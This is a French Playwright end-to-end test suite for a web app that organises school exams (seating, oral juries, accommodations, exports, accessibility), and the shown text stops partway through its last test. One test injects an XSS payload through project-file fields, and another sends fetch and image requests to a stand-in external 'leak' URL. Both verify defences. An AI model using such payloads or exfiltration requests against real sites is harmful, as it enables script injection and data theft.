// Tests de bout en bout dans Chromium (npm run test:e2e).
// En local : CHROME_PATH=/chemin/vers/chrome npm run test:e2e
// En CI : `npx playwright install --with-deps chromium` puis npm run test:e2e
const test = require('node:test');
const assert = require('node:assert/strict');
const http = require('http');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { chromium } = require('playwright');

const root = path.join(__dirname, '..', '..');
const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.svg': 'image/svg+xml', '.woff2': 'font/woff2', '.ttf': 'font/ttf' };
let server, base, browser;

test.before(async () => {
    server = http.createServer((req, res) => {
        const p = path.join(root, decodeURIComponent(req.url.split('?')[0]).replace(/^\/$/, '/index.html'));
        if (!p.startsWith(root) || !fs.existsSync(p) || fs.statSync(p).isDirectory()) { res.writeHead(404); return res.end(); }
        res.writeHead(200, { 'Content-Type': TYPES[path.extname(p)] || 'application/octet-stream' });
        fs.createReadStream(p).pipe(res);
    });
    await new Promise(r => server.listen(0, '127.0.0.1', r));
    base = `http://127.0.0.1:${server.address().port}/index.html`;
    browser = await chromium.launch(process.env.CHROME_PATH ? { executablePath: process.env.CHROME_PATH, args: ['--no-sandbox'] } : {});
});
test.after(async () => { await browser.close(); server.close(); });

async function ouvrir(options = {}) {
    const ctx = await browser.newContext({ viewport: { width: 1280, height: 800 }, acceptDownloads: true, ...options });
    const page = await ctx.newPage();
    const erreurs = [], externes = [];
    page.on('pageerror', e => erreurs.push(String(e)));
    // requêtes réellement parties (celles bloquées par la politique de sécurité n'aboutissent pas)
    page.on('requestfinished', r => { if (!/^(http:\/\/127\.0\.0\.1|data:|blob:)/.test(r.url())) externes.push(r.url()); });
    page.on('dialog', d => d.accept());
    await page.goto(base);
    await page.waitForFunction(() => typeof window.cleanDB === 'function');
    return { ctx, page, erreurs, externes };
}
const sections = page => page.evaluate(() => [...document.querySelectorAll('.content .section')].map(s => s.id));
const aller = (page, id) => page.evaluate(id => nav(id, document.querySelector(`[onclick*="'${id}'"]`) || document.createElement('button')), id);
function fichierTemp(nom, contenu) { const p = path.join(os.tmpdir(), nom); fs.writeFileSync(p, contenu); return p; }

test('les écrans s\'ouvrent sans erreur ni requête vers Internet', async () => {
    const { ctx, page, erreurs, externes } = await ouvrir();
    const ids = await sections(page);
    assert.ok(ids.length >= 30, `${ids.length} sections`);
    for (const id of ids) { await aller(page, id); }
    assert.deepEqual(erreurs, []);
    assert.deepEqual(externes, []);
    await ctx.close();
});

test('un fichier projet piégé ne s\'exécute pas', async () => {
    const { ctx, page, erreurs } = await ouvrir();
    const piege = '<img src=x onerror="window.__xss=1">';
    const f = fichierTemp('piege.data', JSON.stringify({
        config: { schoolName: piege }, students: [{ id: 'S1', nom: piege, prenom: piege, classe: '3A' }],
        rooms: [{ id: 'R1', nom: piege, capacite: 10 }], teachers: [{ id: 'T1', nom: piege, prenom: 'X', matiere: piege }],
        distribution: { [piege]: [{ id: 'S1' }] }
    }));
    await page.setInputFiles('#loadInput', f);
    await page.waitForTimeout(800);
    for (const id of ['data-eleves', 'data-salles', 'data-profs', 'organization', 'planning-rooms', 'dashboard']) await aller(page, id);
    assert.equal(await page.evaluate(() => window.__xss || null), null);
    assert.deepEqual(erreurs, []);
    await ctx.close();
});

test('un fichier qui n\'est pas un projet est refusé sans perdre le projet en cours', async () => {
    const { ctx, page } = await ouvrir();
    await page.evaluate(() => { DB.students.push({ id: 'K1', nom: 'GARDÉ', prenom: 'A', classe: '3A' }); });
    await page.setInputFiles('#loadInput', fichierTemp('faux.data', '[1,2,3]'));
    await page.waitForTimeout(500);
    assert.equal(await page.evaluate(() => DB.students.length), 1);
    await ctx.close();
});

test('répartition : 600 élèves placés, scripteur seul, aides orales regroupées, tiers-temps à part', async () => {
    const { ctx, page, erreurs } = await ouvrir();
    const r = await page.evaluate(() => {
        // 5 : scripteur ; 7, 9, 11 : aides orales (lecteur, reformulation, séquençage) ; 13 : dictée aménagée
        const lab = i => i === 5 ? ['SCRIPT', 'TTEMPS'] : i === 7 ? ['LECT'] : i === 9 ? ['MH529', 'TTEMPS'] : i === 11 ? ['MH534'] : i === 13 ? ['DICT', 'TTEMPS'] : i % 40 === 0 ? ['ORDI'] : [];
        for (let i = 0; i < 600; i++) DB.students.push({ id: 'S' + i, nom: 'NOM' + String(i).padStart(3, '0'), prenom: 'P', classe: '3' + 'ABCDEFGH'[i % 8], tt: i % 25 === 0 || [5, 9, 13].includes(i), labels: lab(i) });
        for (let i = 0; i < 25; i++) DB.rooms.push({ id: 'R' + i, nom: 'Salle ' + (100 + i), capacite: 26, isTT: i < 2, isAmen: i === 1 || i === 2 });
        DB.rooms.push({ id: 'I1', nom: 'Bureau A', capacite: 1, isSolo: true, isTT: true }, { id: 'I2', nom: 'Bureau B', capacite: 1, isSolo: true });
        DB.rooms.push({ id: 'F1', nom: 'Salle reformulation', capacite: 8, isTT: true, isReform: true });
        wizData.selectedTTIds = DB.students.filter(s => s.tt).map(s => normalizeStudentId(s.id));
        document.body.insertAdjacentHTML('beforeend', '<div hidden><input type=radio name=wizSortMode value=alpha checked><input type=radio name=wizFillTT value=balanced checked><input type=radio name=wizFillStd value=balanced checked></div>');
        const t = performance.now(); executeDistribution(); const ms = performance.now() - t;
        const places = Object.entries(DB.distribution).filter(([k]) => k !== 'Zone Tampon').reduce((n, [, l]) => n + l.length, 0);
        const salleDe = id => Object.keys(DB.distribution).find(k => DB.distribution[k].some(s => s.id === id));
        return { ms, places, solo: [...DB.distribution['Bureau A'], ...DB.distribution['Bureau B']].map(s => s.id),
            tampon: (DB.distribution['Zone Tampon'] || []).map(s => s.id + ':' + s.labels.join('+') + ':' + s.tt), reform: DB.distribution['Salle reformulation'].map(s => s.id).sort(), dict: salleDe('S13'), ttDict: DB.rooms.find(x => x.nom === salleDe('S13')).isTT };
    });
    assert.ok(r.ms < 1000, `${r.ms} ms`);
    assert.equal(r.places, 600, JSON.stringify(r.tampon));
    assert.deepEqual(r.solo, ['S5'], 'seul le scripteur est en salle individuelle');
    assert.deepEqual(r.reform, ['S11', 'S7', 'S9'], 'aides orales regroupées');
    assert.ok(r.dict !== 'Salle reformulation' && !/Bureau/.test(r.dict) && r.ttDict, 'dictée aménagée en salle tiers-temps');
    assert.deepEqual(erreurs, []);
    await ctx.close();
});

test('anonymat : 700 élèves sans classe, codes uniques, page réactive', async () => {
    const { ctx, page } = await ouvrir();
    await page.evaluate(() => { for (let i = 0; i < 700; i++) DB.students.push({ id: 'A' + i, nom: 'N' + i, prenom: 'P', classe: '' }); generateAnonymityCodes(); });
    await page.click('#sc-ok');
    const r = await page.evaluate(() => { const c = DB.students.map(s => s.anonymat); return { n: new Set(c).size, ex: c[0] }; });
    assert.equal(r.n, 700);
    assert.match(r.ex, /^DNB\d{4}-\d{4}$/);
    await ctx.close();
});

test('réouverture : une correction de nom apparaît dans la répartition', async () => {
    const { ctx, page } = await ouvrir();
    const f = fichierTemp('repart.data', JSON.stringify({
        config: {}, students: [{ id: 'S1', nom: 'MARTIN', prenom: 'Léa', classe: '3A' }], rooms: [{ id: 'R1', nom: 'Salle 1', capacite: 10 }],
        distribution: { 'Salle 1': [{ id: 'S1', nom: 'MARTIN', prenom: 'Léa', classe: '3A' }] }
    }));
    await page.setInputFiles('#loadInput', f);
    await page.waitForTimeout(600);
    await page.evaluate(() => editStudent('S1'));
    await page.fill('#fen-nom', 'Martin-Durand');
    await page.click('.fen-form button[type=submit]');
    assert.equal(await page.evaluate(() => DB.distribution['Salle 1'][0].nom), 'MARTIN-DURAND');
    await ctx.close();
});

test('oral : pauses et langues réaffichées après ouverture d\'un projet', async () => {
    const { ctx, page } = await ouvrir();
    const f = fichierTemp('oral.data', JSON.stringify({
        config: {}, students: [], oralConfig: { general: { date: '2027-06-10' }, pauses: [{ start: '12:00', end: '13:30', label: 'Déjeuner' }], languages: ['Espagnol'], distribution: {}, students: [], teachers: [] }
    }));
    await page.setInputFiles('#loadInput', f);
    await page.waitForTimeout(600);
    await aller(page, 'sec-oral-config');
    const txt = await page.locator('#sec-oral-config').innerText();
    assert.ok(txt.includes('Déjeuner'), 'pause affichée');
    assert.ok(txt.includes('Espagnol'), 'langue affichée');
    await ctx.close();
});

test('convocation élève : l\'oral V2 apparaît', async () => {
    const { ctx, page, erreurs } = await ouvrir();
    await page.evaluate(() => {
        DB.students = [{ id: 'S1', nom: 'MARTIN', prenom: 'Léa', classe: '3A', grades: {} }];
        DB.rooms = [{ id: 'R1', nom: 'Salle 12', capacite: 20 }]; DB.distribution = { 'Salle 12': [DB.students[0]] };
        DB.oralConfig.general = { date: '2027-06-10' };
        DB.oralConfig.teachers = [{ id: 'x', nom: 'DURAND', prenom: 'Paul', jury: '2', salle: 'B104' }];
        DB.oralConfig.distribution = { '2': [{ students: [{ id: 'o1', nom: 'Martin', prenom: 'Léa' }], startTime: '09:15', endTime: '09:30' }] };
    });
    assert.deepEqual(await page.evaluate(() => { const a = getStudentOralAssignment(DB.students[0]); return [a.time, a.juryName, a.room]; }), ['09:15', '2', 'B104']);
    const dl = page.waitForEvent('download');
    await page.evaluate(() => exportConvocationStudents('S1'));
    await page.click('#sc-ok');
    const d = await dl;
    assert.match(d.suggestedFilename(), /\.pdf$/i);
    assert.deepEqual(erreurs, []);
    await ctx.close();
});

test('effacement : toutes les données du navigateur supprimées', async () => {
    const { ctx, page } = await ouvrir();
    await page.evaluate(() => { DB.students.push({ id: 'S1', nom: 'X', prenom: 'Y' }); autoSave(); createNamedBackup('t'); });
    assert.ok((await page.evaluate(() => Object.keys(localStorage))).length >= 2);
    await page.click('.btn-wipe');
    await page.fill('#wipe-confirm', 'EFFACER');
    await Promise.all([page.waitForNavigation(), page.click('[data-wipe=ok]')]);
    await page.waitForTimeout(800);
    assert.deepEqual(await page.evaluate(() => Object.keys(localStorage).filter(k => k !== 'DNB_DarkMode')), []);
    await ctx.close();
});

test('mobile 390 px : aucun écran ne déborde horizontalement', async () => {
    const { ctx, page } = await ouvrir({ viewport: { width: 390, height: 800 } });
    const trop = [];
    for (const id of await sections(page)) {
        await aller(page, id);
        const w = await page.evaluate(() => document.documentElement.scrollWidth);
        if (w > 392) trop.push(`${id}:${w}`);
    }
    assert.deepEqual(trop, []);
    await ctx.close();
});

const PROJET_COMPLET = fs.readFileSync(path.join(__dirname, 'fixtures', 'projet-pdf.js'), 'utf8');

// Tous les écrans, sur un projet rempli (les défauts n'apparaissent souvent qu'avec des données)
async function auditAccessibilite(options = {}) {
    // Animations coupées : axe mesurerait sinon des couleurs en cours de fondu
    const { ctx, page, erreurs } = await ouvrir({ reducedMotion: 'reduce', ...options });
    await page.evaluate(`(() => { ${PROJET_COMPLET} })()`);
    await page.addScriptTag({ path: require.resolve('axe-core/axe.min.js') });
    const problemes = [], debordements = [];
    for (const id of await sections(page)) {
        await aller(page, id);
        await page.waitForTimeout(150);
        const v = await page.evaluate(async id => (await axe.run(document.getElementById(id) || document, { runOnly: ['wcag2a', 'wcag2aa', 'wcag21aa'] })).violations
            .filter(x => x.impact === 'critical' || x.impact === 'serious').map(x => `${x.id} (${x.nodes.length}) ${x.nodes[0].target.join(' ')}`), id);
        v.forEach(x => problemes.push(`${id}: ${x}`));
        if (await page.evaluate(() => document.documentElement.scrollWidth > window.innerWidth + 2)) debordements.push(id);
    }
    await ctx.close();
    return { problemes, debordements, erreurs };
}

test('accessibilité : aucune violation critique ou sérieuse sur les 35 écrans remplis (axe-core)', { timeout: 300000 }, async () => {
    const { problemes, erreurs } = await auditAccessibilite();
    assert.deepEqual(problemes, []);
    assert.deepEqual(erreurs, []);
});

test('accessibilité sur téléphone : écrans remplis sans violation ni débordement', { timeout: 300000 }, async () => {
    const { problemes, debordements } = await auditAccessibilite({ viewport: { width: 390, height: 844 }, isMobile: true, hasTouch: true });
    assert.deepEqual(problemes, []);
    assert.deepEqual(debordements, []);
});

test('aucune fonction n\'est définie deux fois (seules les enveloppes connues remplacent une fonction)', async () => {
    // Chaque script signale, après son chargement, les fonctions globales qu'il a remplacées.
    const ctx = await browser.newContext();
    await ctx.route('**/js/**/*.js', async route => {
        const url = new URL(route.request().url());
        if (url.pathname.includes('/vendor/')) return route.continue();
        const r = await route.fetch();
        await route.fulfill({ response: r, body: (await r.text()) + `\n;window.__snap && window.__snap(${JSON.stringify(url.pathname)});` });
    });
    await ctx.addInitScript(() => {
        const vus = new Map();
        window.__remplacees = [];
        window.__snap = f => {
            for (const k of Object.getOwnPropertyNames(window)) {
                let v; try { v = window[k]; } catch { continue; }
                if (typeof v !== 'function' || k.startsWith('__')) continue;
                const prec = vus.get(k);
                if (prec && prec.fn !== v) window.__remplacees.push(`${k} : ${prec.f} -> ${f}`);
                if (!prec || prec.fn !== v) vus.set(k, { fn: v, f });
            }
        };
    });
    const page = await ctx.newPage();
    await page.goto(base);
    await page.waitForFunction(() => typeof window.cleanDB === 'function');
    // Enveloppes voulues : elles appellent la version précédente
    const ENVELOPPES = /^(parseFloat|parseInt|alert|handleFileSelect|nav|renderDashboard|renderOralTeachersTable) |-> \/js\/securite\.js$/;
    const remplacees = (await page.evaluate(() => window.__remplacees)).filter(x => !ENVELOPPES.test(x));
    assert.deepEqual(remplacees, []);
    await ctx.close();
});

test('effectifs par salle et bordereaux vierges : accessibles par un bouton', async () => {
    const { ctx, page, erreurs } = await ouvrir();
    await page.evaluate(`(() => { ${PROJET_COMPLET} })()`);
    // Le jeu d'essai laisse ouvertes des fenêtres de paramétrage : on les ferme comme un utilisateur
    await page.evaluate(() => [...document.body.children].forEach(o => { const c = getComputedStyle(o); if (c.position === 'fixed' && +c.zIndex >= 9999 && o.offsetWidth >= innerWidth) o.remove(); }));
    await aller(page, 'organization');
    const [pdf] = await Promise.all([page.waitForEvent('download'), page.click('#organization button:has-text("Effectifs par salle")')]);
    assert.match(pdf.suggestedFilename(), /\.pdf$/);
    await aller(page, 'res-import');
    const [xlsx] = await Promise.all([page.waitForEvent('download'), page.click('#res-import button:has-text("Bordereaux vierges")')]);
    assert.match(xlsx.suggestedFilename(), /\.xlsx$/);
    // PowerPoint n'est pas chargé au démarrage, seulement au premier export
    assert.equal(await page.evaluate(() => typeof window.PptxGenJS), 'undefined');
    assert.deepEqual(erreurs, []);
    await ctx.close();
});

test('politique de sécurité : aucune donnée ne peut partir vers un site extérieur', async () => {
    const { ctx, page, externes } = await ouvrir();
    const r = await page.evaluate(async () => {
        let fetchBloque = false;
        try { await fetch('https://exemple-exterieur.invalid/fuite?x=1'); } catch (e) { fetchBloque = true; }
        const img = new Image(); img.src = 'https://exemple-exterieur.invalid/pixel.gif';
        await new Promise(r => setTimeout(r, 300));
        return { fetchBloque };
    });
    assert.equal(r.fetchBloque, true);
    assert.deepEqual(externes, [], 'aucune requête externe partie');
    await ctx.close();
});

test('exports Excel, PDF, Excel anonyme et PowerPoint fonctionnent', async () => {
    const { ctx, page, erreurs } = await ouvrir();
    await page.evaluate(() => {
        for (let i = 0; i < 20; i++) DB.students.push({ id: 'S' + i, nom: 'N' + i, prenom: 'P', classe: '3A', sexe: i % 2 ? 'M' : 'F', grades: { fr: 12, math: 11, hg: 10, svt: 12, pc: 13, oral: 14, genAvg: 12 } });
        DB.rooms = [{ id: 'R1', nom: 'Salle 1', capacite: 30 }]; DB.distribution = { 'Salle 1': [...DB.students] };
    });
    for (const [appel, motif] of [['exportSignXLSX', /\.xlsx$/], ['exportSignPDF', /\.pdf$/], ['exportAnonymousGradeSheet', /\.xlsx$/], ['exportDatavisPPTX', /\.pptx$/]]) {
        const dl = page.waitForEvent('download', { timeout: 20000 });
        await page.evaluate(a => setTimeout(() => window[a](), 0), appel);
        assert.match((await dl).suggestedFilename(), motif, appel);
    }
    assert.deepEqual(erreurs, []);
    await ctx.close();
});

test('équipe : rétroplanning, agenda .ics, rééquilibrage sans conflit, encart du tableau de bord', async () => {
    const { ctx, page, erreurs } = await ouvrir();
    await page.evaluate(() => {
        DB.exams.forEach((e, i) => { e.date = i < 3 ? '2027-01-12' : '2027-01-13'; });
        for (let i = 0; i < 120; i++) DB.students.push({ id: 'S' + i, nom: 'N' + i, prenom: 'P', classe: '3A', sexe: 'F' });
        for (let i = 0; i < 5; i++) DB.rooms.push({ id: 'R' + i, nom: 'Salle ' + (10 + i), capacite: 24 });
        DB.distribution = {}; DB.rooms.forEach((r, i) => { DB.distribution[r.nom] = DB.students.slice(i * 24, (i + 1) * 24); });
        ['MARTIN', 'DURAND', 'PETIT', 'MOREAU', 'LEROY', 'ROUX', 'FAURE', 'BLANC'].forEach((n, i) => DB.teachers.push({ id: 'T' + i, civ: 'M.', nom: n, prenom: 'A' }));
        DB.teachers[7].noHSE = true;
        DB.planning = {};
        DB.exams.forEach((e, ei) => DB.rooms.forEach((r, ri) => { const k = `${ei}_${r.nom}_std_0_0`; if (getPlanningDuty(k)) DB.planning[k] = window.getTeacherPlanningName(DB.teachers[ri]); }));
    });
    await page.click('#btnEquipe');
    assert.ok(await page.locator('.org-tache').count() >= 15);
    // cocher une tâche : mémorisé dans le projet
    const id = await page.locator('.org-tache input[type=checkbox]:not([disabled])').first().getAttribute('data-id');
    await page.locator(`#org-t-${id}`).check();
    assert.equal(await page.evaluate(i => DB.organisation.taches[i].fait, id), true);
    // agenda
    const dl = page.waitForEvent('download');
    await page.click('[data-org=ics]');
    const chemin = await (await dl).path();
    const ics = fs.readFileSync(chemin, 'utf8');
    assert.match(ics, /BEGIN:VCALENDAR/);
    assert.ok((ics.match(/BEGIN:VEVENT/g) || []).length >= 10);
    // équité
    await page.click('[data-org=onglet][data-o=equite]');
    const avant = Number(await page.locator('.org-compteur strong').first().textContent());
    await page.click('[data-org=proposer]');
    assert.ok(await page.locator('.org-suggestions li').count() > 0);
    await page.click('[data-org=tout-appliquer]');
    const apres = Number(await page.locator('.org-compteur strong').first().textContent());
    assert.ok(apres > avant, `${avant} → ${apres}`);
    const r = await page.evaluate(() => {
        const occ = {}; let conflits = 0;
        Object.entries(DB.planning).forEach(([k, n]) => {
            const d = getPlanningDuty(k); if (!d) return;
            (occ[n] = occ[n] || []).forEach(x => { if (x.date === d.exam.date && toMin(x.s) < toMin(d.slot.end) && toMin(d.slot.start) < toMin(x.e)) conflits++; });
            occ[n].push({ date: d.exam.date, s: d.slot.start, e: d.slot.end });
        });
        return { conflits, blanc: Object.values(DB.planning).filter(n => /BLANC/.test(n)).length };
    });
    assert.equal(r.conflits, 0, 'aucun professeur sur deux salles en même temps');
    assert.equal(r.blanc, 0, 'refus d\'HSE respecté');
    // encart du tableau de bord
    await page.click('#btnDashboard');
    assert.equal(await page.locator('#org-widget').count(), 1);
    assert.deepEqual(erreurs, []);
    await ctx.close();
});
test('oral « un jury par classe » : PP président, second membre selon l\'emploi du temps, retour aux jurys fixes', async () => {
    const { ctx, page, erreurs } = await ouvrir();
    await page.evaluate(() => {
        ['MARTIN', 'DURAND', 'PETIT', 'LEROY', 'ROUX', 'FAURE', 'BLANC', 'GIRARD'].forEach((n, i) => DB.teachers.push({ id: 'T' + i, civ: i % 2 ? 'Mme' : 'M.', nom: n, prenom: 'Alex' }));
        DB.oralConfig.general = { date: '2027-05-20', start: '08:30', end: '12:30' };
        DB.oralConfig.pauses = [];
        DB.oralConfig.students = [];
        [['3A', 8], ['3B', 12]].forEach(([cl, n]) => { for (let i = 0; i < n; i++) DB.oralConfig.students.push({ id: cl + i, nom: 'N' + cl + i, prenom: 'P', classe: cl, parcours: 'Général' }); });
        // ancien jury fixe, à retrouver au retour
        DB.oralConfig.teachers = [{ id: 'T6', civ: 'M.', nom: 'BLANC', prenom: 'Alex', jury: '1', salle: 'Salle 9' }];
    });
    await aller(page, 'sec-oral-jurys');
    await page.check('#oral-jury-classe input[name="jpp-mode"][value="classe"]');
    // Export EDT en CSV Windows-1252, séparateur « ; » (cas courant)
    const lignes = ['Jour;Heure début;Durée;Professeur;Classe;Matière',
        'mercredi 20/05/2027;08h30;1h00;M. MARTIN A.;3ème A;Maths',
        'mercredi 20/05/2027;09h30;1h00;Mme PETIT A.;3ème A;Français',
        'mercredi 20/05/2027;10h30;2h00;M. ROUX A.;3ème A;SVT',
        'mercredi 20/05/2027;08h30;2h00;Mme LEROY A.;3ème B;Histoire',
        'mercredi 20/05/2027;10h30;1h00;Mme FAURE A.;3ème B;Anglais',
        'mercredi 20/05/2027;08h30;4h00;Mme GIRARD A.;5ème C;EPS',
        'mardi 19/05/2027;08h30;1h00;M. BLANC A.;3ème A;Arts'].join('\r\n');
    const octets = Buffer.from(lignes.replace(/[éèÉ]/g, c => ({ 'é': '\u00e9', 'è': '\u00e8', 'É': '\u00c9' })[c]), 'latin1');
    await page.setInputFiles('#oral-jury-classe input[data-jpp="import"]', fichierTemp('cours.csv', octets));
    await page.waitForFunction(() => (DB.oralConfig.juryClasse.cours || []).length === 6);
    await page.selectOption('#oral-jury-classe select[data-jpp="pp"][data-classe="3A"]', 'T0');
    await page.selectOption('#oral-jury-classe select[data-jpp="pp"][data-classe="3B"]', 'T1');
    const r = await page.evaluate(() => {
        const rot = oralRotation();
        const nom = (cl, h) => { const t = rot.jurys[cl].find(x => OralJuryPP.minutesEnHeure(x.debut) === h); return t && t.membre ? t.membre.nom : null; };
        return { a830: nom('3A', '08:30'), a930: nom('3A', '09:30'), a1030: nom('3A', '10:30'), b830: nom('3B', '08:30'), b1130: nom('3B', '11:30'), aPourvoir: rot.aPourvoir };
    });
    assert.equal(r.a830, null, '8h30 en 3A : cours du professeur principal → à pourvoir');
    assert.equal(r.a930, 'M. PETIT Alex'); // civilité de l'export ignorée, celle de la base fait foi
    assert.equal(r.a1030, 'M. ROUX Alex');
    assert.equal(r.b830, 'Mme LEROY Alex');
    assert.equal(r.b1130, null, '11h30 en 3B : pas de cours');
    assert.equal(r.aPourvoir, 2);
    // Une heure à pourvoir : tous les enseignants sont listés avec leur situation
    const groupes830 = await page.locator('#oral-jury-classe select[data-cle="3A|08:30"] optgroup').evaluateAll(g => g.map(x => x.label + ' : ' + x.textContent));
    assert.ok(groupes830.some(g => /BLANC/.test(g)), 'BLANC (sans cours) proposé');
    assert.ok(groupes830.some(g => /^Ont cours.*GIRARD.*cours avec 5/.test(g)), 'GIRARD signalé en cours avec une 5e');
    await page.selectOption('#oral-jury-classe select[data-cle="3A|08:30"]', 'id:T6');
    assert.equal(await page.evaluate(() => oralRotation().aPourvoir), 1);
    // Répartition : chaque candidat passe devant le jury de sa classe
    await page.evaluate(() => runOralAlgorithm());
    // Le bilan signale les heures restées fermées faute de second membre
    const bilan = page.locator('button', { hasText: /^OK$/ }).last();
    assert.match(await page.locator('body').innerText(), /sans second membre sont restées fermées/);
    await bilan.click();
    const d = await page.evaluate(() => Object.fromEntries(Object.entries(DB.oralConfig.distribution).map(([j, l]) => [j, [...new Set(l.flatMap(s => s.students.map(x => x.classe)))]])));
    assert.deepEqual(d, { '3A': ['3A'], '3B': ['3B'] });
    assert.equal(await page.evaluate(() => getSecondMembreOral('3A', '08:30')), 'M. BLANC Alex');
    // La répartition suit le jury : 3B n'a personne à 11h30, aucun passage n'y commence (9 élèves sur 12 placés)
    const avant3B = await page.evaluate(() => DB.oralConfig.distribution['3B'].map(s => s.startTime));
    assert.equal(avant3B.length, 9);
    assert.ok(avant3B.every(t => t < '11:30'));
    // Désigner quelqu'un rouvre l'heure : la répartition se recalcule seule et place les 12 élèves
    await aller(page, 'sec-oral-jurys');
    await page.selectOption('#oral-jury-classe select[data-cle="3B|11:30"]', 'id:T6');
    await page.waitForFunction(() => DB.oralConfig.distribution['3B'].length === 12);
    assert.ok(await page.evaluate(() => DB.oralConfig.distribution['3B'].some(s => s.startTime >= '11:30')));
    assert.match(await page.locator('#oral-jury-classe .jpp-classe').nth(1).innerText(), /11:30–12:30 · 3 passages/);
    // Jury complémentaire : 4 élèves de 3B de plus ne tiennent plus dans le jury de la classe
    await page.evaluate(() => {
        for (let i = 12; i < 16; i++) DB.oralConfig.students.push({ id: '3B' + i, nom: 'Z' + i, prenom: 'P', classe: '3B', parcours: 'Général' });
        DB.teachers.push({ id: 'T8', civ: 'Mme', nom: 'NOEL', prenom: 'Alex' }, { id: 'T9', civ: 'M.', nom: 'VIDAL', prenom: 'Alex' });
        runOralAlgorithm({ silencieux: true });
        renderOralJuryClasse();
    });
    assert.match(await page.locator('#oral-jury-classe').innerText(), /4 élève\(s\) sans place/);
    await page.click('#oral-jury-classe [data-jpp="comp-ajouter"]');
    const groupes = await page.locator('#oral-jury-classe select[data-champ="president"] optgroup').evaluateAll(g => g.map(x => x.label + ' : ' + x.textContent));
    assert.ok(groupes.some(g => /^Libres sur toute la plage.*NOEL/.test(g)), 'NOEL proposé comme libre');
    assert.ok(groupes.some(g => /^Déjà pris.*GIRARD.*cours 5/.test(g)), 'GIRARD signalé en cours');
    assert.ok(!groupes.join(' ').includes('MARTIN'), 'un professeur principal n\'est pas proposé');
    await page.selectOption('#oral-jury-classe select[data-champ="president"]', 'T8');
    await page.selectOption('#oral-jury-classe select[data-champ="membre"]', 'T9');
    await page.waitForFunction(() => (DB.oralConfig.distribution.C1 || []).length === 4);
    const repartC1 = await page.evaluate(() => ({ b: DB.oralConfig.distribution['3B'].length, c1: DB.oralConfig.distribution.C1.map(s => s.students[0].classe), membre: getSecondMembreOral('C1', '08:30') }));
    assert.deepEqual(repartC1, { b: 12, c1: ['3B', '3B', '3B', '3B'], membre: 'M. VIDAL Alex' });
    assert.match(await page.locator('#oral-jury-classe').innerText(), /Tous les élèves ont une place/);
    // Documents
    for (const bouton of ['pdf-rotation', 'pdf-convocations']) {
        await aller(page, 'sec-oral-jurys');
        const dl = page.waitForEvent('download');
        await page.click(`#oral-jury-classe [data-jpp="${bouton}"]`);
        assert.match((await dl).suggestedFilename(), /^Oral_.*_\d{4}\.pdf$/);
    }
    // Retour aux jurys fixes : l'ancienne composition revient
    await page.check('#oral-jury-classe input[name="jpp-mode"][value="fixe"]');
    assert.deepEqual(await page.evaluate(() => DB.oralConfig.teachers.filter(t => t.jury).map(t => t.nom + ':' + t.jury)), ['BLANC:1']);
    assert.deepEqual(erreurs, []);
    await ctx.close();
});
test('oral : le dernier passage avant une pause s\'harmonise pendant la pause', async () => {
    const { ctx, page, erreurs } = await ouvrir();
    const r = await page.evaluate(() => {
        DB.oralConfig.modeJury = 'fixe';
        DB.oralConfig.general = { date: '2027-05-20', start: '09:30', end: '12:00' };
        DB.oralConfig.pauses = [{ start: '10:25', end: '10:40', label: 'Récréation' }];
        DB.oralConfig.teachers = [{ id: 'T1', civ: 'M.', nom: 'MARTIN', prenom: 'A', jury: '1', salle: '' }];
        DB.oralConfig.students = ['A', 'B', 'C', 'D', 'E'].map((n, i) => ({ id: 'E' + i, nom: n, prenom: 'P', classe: '3A', parcours: 'Général' }));
        runOralAlgorithm({ silencieux: true });
        const auto = DB.oralConfig.distribution['1'].map(s => s.startTime + '-' + s.endTime);
        recalculateJuryTimes('1');
        return { auto, apresDeplacement: DB.oralConfig.distribution['1'].map(s => s.startTime + '-' + s.endTime) };
    });
    // 10:10-10:25 : passage fini avant la pause de 10:25, harmonisation de 10:25 à 10:30 pendant la pause
    const attendu = ['09:30-09:45', '09:50-10:05', '10:10-10:25', '10:40-10:55', '11:00-11:15'];
    assert.deepEqual(r.auto, attendu);
    assert.deepEqual(r.apresDeplacement, attendu);
    assert.deepEqual(erreurs, []);
    await ctx.close();
});

test('aménagements : import INCLUSCOL, filtre et tri par type, PDF groupé', async () => {
    const { ctx, page, erreurs } = await ouvrir();
    await page.evaluate(() => {
        DB.students.push({ id: 'I1', nom: 'FICTIF', prenom: 'Alba', classe: '3A', labels: [] });
        DB.students.push({ id: 'I2', nom: 'EXEMPLE', prenom: 'Bérénice', classe: '3B', labels: ['ORDI'] });
        DB.students.push({ id: 'I3', nom: 'TEMOIN', prenom: 'Côme', classe: '3A', labels: [] });
        // Classeur au format de l'extraction INCLUSCOL (données fictives)
        const ws = XLSX.utils.aoa_to_sheet([
            ['nom', 'prenom', 'date de naissance', 'Téléphone représentant légal ou candidat', 'Adresse mail représentant légal ou candidat', 'classe', 'examen', 'type de procédure', 'Plans', 'Amenagement Candidat', 'Amenagement Equipe Pédagogique'],
            ['FICTIF', 'Alba', '01/01/2012', '0600000000', 'x@example.org', '', 'DNB', 'simplifiée', 'PAP', '', 'MH102, MH665, MH611'],
            ['Exemple', 'Berenice', '02/02/2012', '0600000001', 'y@example.org', '', 'DNB', 'simplifiée', 'PPS', 'MH402', 'MH513, MH533'],
            ['INCONNU', 'Personne', '03/03/2012', '', '', '', 'DNB', 'simplifiée', 'PAP', '', 'MH102'],
        ]);
        const wb = XLSX.utils.book_new();
        XLSX.utils.book_append_sheet(wb, ws, 'Sheet1');
        window.__xlsxTest = XLSX.write(wb, { type: 'base64', bookType: 'xlsx' });
    });
    const fichier = { name: 'extraction.xlsx', mimeType: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet', buffer: Buffer.from(await page.evaluate(() => window.__xlsxTest), 'base64') };

    // L'import se fait dans l'onglet, sans quitter l'interface
    await page.evaluate(() => nav('data-amenagements', document.querySelector("[onclick*=\"'data-amenagements'\"]")));
    await page.click('text=Importer INCLUSCOL');
    assert.equal(await page.isVisible('#incluscolZone .incluscol-depot'), true);
    assert.equal(await page.isVisible('#data-amenagements'), true);
    await page.setInputFiles('#incluscolFichier', fichier);
    await page.waitForSelector('#incluscolZone [data-act="ok"]');
    assert.match(await page.textContent('#incluscolZone h3'), /2 élève\(s\) retrouvé\(s\) sur 3/);
    assert.match(await page.textContent('#incluscolZone'), /INCONNU Personne/);
    assert.match(await page.textContent('#incluscolZone'), /demandes/);
    assert.equal(await page.$$eval('.incluscol-voile', v => v.length), 0, 'pas de fenêtre par-dessus');
